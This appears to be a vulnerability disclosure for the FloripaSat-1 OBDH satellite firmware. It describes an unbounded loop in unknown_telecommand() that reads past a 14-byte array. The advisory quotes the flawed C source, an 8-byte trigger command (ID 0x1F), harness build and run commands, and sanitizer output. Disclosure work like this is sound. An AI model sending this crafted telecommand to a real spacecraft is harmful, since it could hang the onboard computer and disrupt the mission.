### Overview

- Vendor : SpaceLab, Universidade Federal de Santa Catarina
- Product : FloripaSat-1 OBDH firmware
- Version : 1.1.0, commit e24bf3e
- Vulnerability Class : Out-of-bounds Read (CWE-125)

### Description

A vulnerability was identified in `unknown_telecommand()` in the FloripaSat-1 OBDH firmware (version 1.1.0, Production). The response-copy loop uses the constant `sizeof(ays)-1` as its condition without an upper bound on the index. Any unregistered command ID that reaches the default switch branch invokes this handler outside hibernation. The loop reads `ays[14]` beyond the 14-byte array and continues advancing its 16-bit index. A single 8-byte command with ID `0x1F` reproduces the issue; AddressSanitizer/UBSan reports the out-of-bounds read at `communications_task.c:967`, and the uninstrumented handler does not return within the observation window.

### Vulnerability details

`obdh/firmware/src/communications_task.c:224-230` — unregistered IDs enter the default branch:

```c
default:
    debug_print_event_from_module(DEBUG_WARNING, "Tasks", "Unknown telecommand received! Nothing to do!");
    debug_new_line();

    unknown_telecommand(received_telecommand);

    break;
```

`obdh/firmware/src/communications_task.c:938-942` and `:965-970` — the handler returns early only in hibernation, then executes the constant-condition loop:

```c
void unknown_telecommand(telecommand_t telecommand)
{
    if (read_current_operation_mode() == HIBERNATION_MODE) {
        return;
    }
```

```c
uint8_t ays[] = "Are you sure?";
for(i=0; sizeof(ays)-1; i++) {
    pkt_pl[i+1+7+7] = ays[i];
}

ngham_TxPktGen(&ngham_packet, pkt_pl, 1+7+7+sizeof(ays)-1);
```

`obdh/firmware/src/communications_task.c:944-952` — the handler declares the packet buffers and the 16-bit index `i` at line 952:

```c
    NGHam_TX_Packet ngham_packet;
    uint8_t ngham_pkt_str[95];
    uint16_t ngham_pkt_str_len;
    uint8_t pkt_pl[35];

    // Packet ID
    pkt_pl[0] = 0x1F;

    uint16_t i = 0;
```

`ays` contains 13 visible characters and a terminating NUL, so `sizeof(ays)` is 14 and the loop condition is always 13. Indices 0 through 12 are the visible characters and index 13 is the terminator; the following iteration reads `ays[14]`. The index is the same `uint16_t i` declared at `communications_task.c:952`, so it continues incrementing and wrapping instead of satisfying an index-based termination condition.

The write through `pkt_pl[i+1+7+7]` has the same missing bound, but the sanitizer report stops at the source read from `ays[i]`.

### PoC

Place the attached `poc/` contents in `harness_sequence/` beside `obdh/`, build the driver, and run from the source-tree root.

The 8-byte command uses an ID that is not handled by an earlier switch case:

```text
1f 50 55 34 35 47 4d 41
```

Deliver the attached hex line as one decoded uplink command:

```bash
bash harness_sequence/build.sh
ASAN_OPTIONS=detect_leaks=0:halt_on_error=1 ./harness_sequence/harness_sequence_asan < harness_sequence/poc.hex
```

For the uninstrumented build, use a 3-second observation window:

```bash
timeout 3 ./harness_sequence/harness_sequence_plain < harness_sequence/poc.hex
```

### Observation

UBSan reports index 14 for the 14-byte array, followed by the AddressSanitizer read report:

```text
INPUT k=0 len=8 id=0x1F
communications_task.c:967:30: runtime error: index 14 out of bounds for type 'uint8_t [14]'
    #0 in unknown_telecommand ../obdh/firmware/src/communications_task.c:967
    #1 in communications_task ../obdh/firmware/src/communications_task.c:228
ERROR: AddressSanitizer: stack-buffer-overflow
READ of size 1
    #0 in unknown_telecommand ../obdh/firmware/src/communications_task.c:967
'ays' (line 965) <== Memory access at offset ... overflows this variable
SUMMARY: AddressSanitizer: stack-buffer-overflow ../obdh/firmware/src/communications_task.c:967 in unknown_telecommand
```

The uninstrumented run remains in the handler beyond 3 seconds. The constant nonzero condition, the missing index comparison and the observed timeout show that processing does not complete after leaving the `ays` array.

The following captures show the actual replay and the diagnostic output described above.

![Out-of-bounds read in unknown_telecommand](image/unknown_telecommand_loop_bound/poc_20261221.png)

### References

- https://github.com/floripasat/obdh (FloripaSat-1 OBDH firmware, version 1.1.0)
